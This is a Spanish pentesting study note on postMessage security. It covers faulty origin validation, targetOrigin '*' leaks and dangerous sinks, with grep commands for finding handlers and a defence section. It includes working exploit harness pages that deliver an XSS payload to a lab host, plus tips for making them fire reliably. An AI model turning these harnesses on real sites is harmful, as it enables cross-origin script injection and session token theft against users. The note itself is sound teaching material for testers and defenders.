---
tags:
  - Web/Red-Team
  - Pentesting/Explotacion
  - XSS
Descripción: "El canal que atraviesa la Same-Origin Policy por diseño: validaciones de origen defectuosas, fugas por targetOrigin y cómo encontrar los handlers"
Fecha de actualización: 2026-12-11
Nota previa: "[[11 - HTML Injection, Content Spoofing y Dangling Markup]]"
Nota siguiente: "[[13 - Escalado de Self-XSS]]"
Area: "[[XSS Avanzado.base|XSS Avanzado]]"
---
`window.postMessage()` es la API estándar para que dos ventanas de **orígenes distintos** se comuniquen. Dicho de otro modo: <mark style="background: #ADCCFFA6;">es un agujero en la [[02 - Same-Origin Policy y CORS|Same-Origin Policy]] abierto a propósito</mark>, y como todo mecanismo que atraviesa un límite de seguridad, su seguridad depende por completo de que los dos extremos validen bien.

Casi nunca lo hacen. Es una de las fuentes de XSS más productivas en bug bounty moderno, porque el código de mensajería lo escribe quien integra un widget y nadie lo audita después.

# El mecanismo

```javascript
// Emisor: manda un mensaje a la ventana destino
ventana.postMessage({tipo: 'auth', token: 'abc'}, 'https://destino.htb');

// Receptor: escucha
window.addEventListener('message', (e) => {
  if (e.origin !== 'https://emisor.htb') return;      // ← la validación crítica
  document.getElementById('x').innerHTML = e.data.html;  // ← el sink
});
```

El objeto del evento trae tres campos que importan: `e.data` (el contenido, que el atacante controla), `e.origin` (el origen del emisor, que el **navegador** fija y no se puede falsear) y `e.source` (referencia a la ventana emisora).

<mark style="background: #FFB8EBA6;">`e.origin` es de fiar: lo pone el navegador</mark>. Toda la superficie de ataque está en que el receptor **no lo compruebe**, lo compruebe mal, o en que el emisor mande datos sensibles a un destino demasiado abierto.

# Las tres clases de bug

## 1. El receptor no valida el origen (o lo valida mal)

El caso dominante. Si no hay comprobación, cualquier página puede abrir la víctima y mandarle lo que quiera. Si la hay, suele estar escrita con la función equivocada:

| Comprobación | Por qué falla | Dominio que la pasa |
| - | - | - |
| `e.origin.indexOf('target.htb') > -1` | Busca la cadena en cualquier posición | `https://target.htb.x.yz` |
| `e.origin.startsWith('https://target.htb')` | No ancla el final | `https://target.htb.x.yz` |
| `e.origin.endsWith('target.htb')` | No ancla el principio | `https://eviltarget.htb` |
| `/target\.htb/.test(e.origin)` | Regex sin anclas ni escape completo | `https://x.yz/?target.htb` |
| `e.origin.match('https://.*\.target\.htb')` | Comodín de subdominio | Cualquier [[00 - Fundamentos de Subdomain Takeover\|subdominio tomado]] |
| `e.source === window.parent` | Comprueba la **ventana**, no el origen | Un iframe anidado del atacante |

<mark style="background: #FF5582A6;">La única comprobación correcta es la igualdad estricta contra una allowlist</mark>: `if (e.origin !== 'https://emisor.htb') return;`, o `['a','b'].includes(e.origin)`.

Y un error de estructura que anula cualquier validación: comprobar el origen **después** de haber usado el dato, o hacer el `return` dentro de un `if` que no cubre todos los caminos.

## 2. El emisor filtra datos con `targetOrigin: '*'`

El segundo parámetro de `postMessage` dice a qué origen se entrega el mensaje. <mark style="background: #FFB86CA6;">Con `'*'`, el mensaje se entrega a **quien sea** que esté en esa ventana</mark>:

```javascript
iframe.contentWindow.postMessage({token: tokenDeSesion}, '*');   // fuga
```

Si el atacante consigue que la ventana destino sea suya —navegando el iframe, o porque el flujo usa `window.opener`— recibe el token. Es una fuga de información que no necesita ningún XSS y que la gente pone por comodidad durante el desarrollo.

## 3. El dato llega a un sink

La inyección propiamente dicha: `e.data` acaba en `innerHTML`, `eval`, `location`, `script.src` o `document.write`. Combinado con el caso 1, es XSS directo desde una página del atacante — <mark style="background: #8000E1A6;">sin necesidad de ningún parámetro reflejado ni de ningún campo almacenado en la aplicación objetivo</mark>.

```javascript
// Receptor vulnerable realista: enrutado por tipo de mensaje, sin validar origen
window.addEventListener('message', (e) => {
  const m = typeof e.data === 'string' ? JSON.parse(e.data) : e.data;
  if (m.action === 'render')   document.body.innerHTML = m.html;
  if (m.action === 'navigate') location = m.url;              // javascript: aquí
  if (m.action === 'config')   Object.assign(window.cfg, m);  // → prototype pollution
});
```

Esa tercera rama conecta con [[09 - Prototype Pollution hacia XSS|prototype pollution]]: un `postMessage` que se mergea en configuración es un source de contaminación de libro.

# Encontrar los handlers

El trabajo real. Tres vías, de menos a más fiable:

**1. La consola de Chrome.** La utilidad `getEventListeners` existe solo en DevTools y te da los listeners registrados con su código:

```javascript
getEventListeners(window).message.forEach(l => console.log(l.listener.toString()));
```

**2. Interceptar el registro**, cuando el listener se añade dinámicamente y quieres verlo todo:

```javascript
// Hay que ejecutarlo ANTES de que la página registre: override de DevTools o extensión
const orig = EventTarget.prototype.addEventListener;
EventTarget.prototype.addEventListener = function (t, f, ...a) {
  if (t === 'message') { console.warn('handler registrado:'); console.log(String(f)); }
  return orig.call(this, t, f, ...a);
};
```

**3. DOM Invader** (Burp) registra automáticamente todos los `postMessage` que la página envía y recibe, con el origen y el contenido, y marca los que llegan a un sink. <mark style="background: #FFB8EBA6;">Es la vía práctica</mark>: enciéndelo, usa la aplicación con normalidad y revisa la pestaña de mensajes.

Y en el bundle, el `grep` directo:

```shell-session
$ grep -nE "addEventListener\(.message|onmessage|\.postMessage\(" bundle.js
$ grep -nE "\.origin *(==|!=|===|!==|\.indexOf|\.startsWith|\.endsWith|\.match)" bundle.js
```

# Explotar: el arnés

Tu exploit es una página propia que abre la víctima y le manda mensajes. Dos variantes según si la aplicación se deja enmarcar:

```html
<!-- Si no manda X-Frame-Options / frame-ancestors: iframe -->
<iframe src="https://target.htb/widget" id="f" onload="go()"></iframe>
<script>
function go() {
  f.contentWindow.postMessage({action:'render', html:'<img src=x onerror=alert(document.domain)>'}, '*');
}
</script>
```

```html
<!-- Si bloquea el enmarcado: ventana nueva (requiere un clic del usuario) -->
<button onclick="w=open('https://target.htb/');setTimeout(()=>w.postMessage({action:'render',html:'<img src=x onerror=alert(document.domain)>'},'*'),2000)">Continuar</button>
```

> [!warning]+ Los dos fallos que arruinan el exploit
> - <mark style="background: #FF5582A6;">**Enviar antes de que el handler exista.**</mark> `onload` del iframe dispara cuando el documento carga, pero el listener puede registrarse después, en un bundle diferido. Solución: mandar el mensaje repetidamente (`setInterval` cada 100 ms durante unos segundos) hasta que funcione.
> - **El formato del dato.** Muchos handlers esperan un **string** JSON y hacen `JSON.parse(e.data)`; otros esperan el objeto ya parseado. Si envías el tipo equivocado, el handler lanza y no pasa nada. Prueba las dos formas antes de concluir que no es explotable.

# Severidad y reporte

<mark style="background: #ADCCFFA6;">Un XSS vía `postMessage` es tan grave como cualquier otro XSS, con una propiedad que conviene destacar en el informe</mark>: no requiere que el payload esté almacenado ni reflejado en la aplicación, así que no hay nada que un WAF pueda inspeccionar ni nada que quede en los logs del servidor. El vector de entrega es un enlace a tu propia página, y para la variante con `iframe` **no hace falta ni un clic** más allá de abrir el enlace.

Lo que hay que incluir: el código del handler vulnerable (con la línea de la validación defectuosa), la página de exploit completa, y si el flujo necesita un clic, decirlo.

# Defensa

```javascript
window.addEventListener('message', (e) => {
  if (e.origin !== 'https://emisor.htb') return;     // igualdad estricta, nunca substring
  if (e.source !== iframeEsperado.contentWindow) return;  // además de el origen, no en su lugar
  const m = e.data;
  if (typeof m !== 'object' || m === null) return;
  if (m.action !== 'render') return;                 // allowlist de acciones
  nodo.textContent = String(m.text);                 // textContent, no innerHTML
});
```

Y en el emisor: <mark style="background: #8000E1A6;">`targetOrigin` explícito siempre, nunca `'*'`</mark>, especialmente si el mensaje lleva datos de sesión.

El siguiente vector no necesita que nadie más que la propia víctima dispare el payload — el problema es convencerla, y hay formas de no necesitarla: [[13 - Escalado de Self-XSS]].

> [!info]+ Fuentes de referencia
> - [MDN — `Window.postMessage()`](https://developer.mozilla.org/en-US/docs/Web/API/Window/postMessage) y su sección *Security concerns*.
> - [PortSwigger — DOM XSS using web messages](https://portswigger.net/web-security/dom-based/controlling-the-web-message-source)
> - [Chrome DevTools — `getEventListeners()`](https://developer.chrome.com/docs/devtools/console/utilities#geteventlisteners-function)
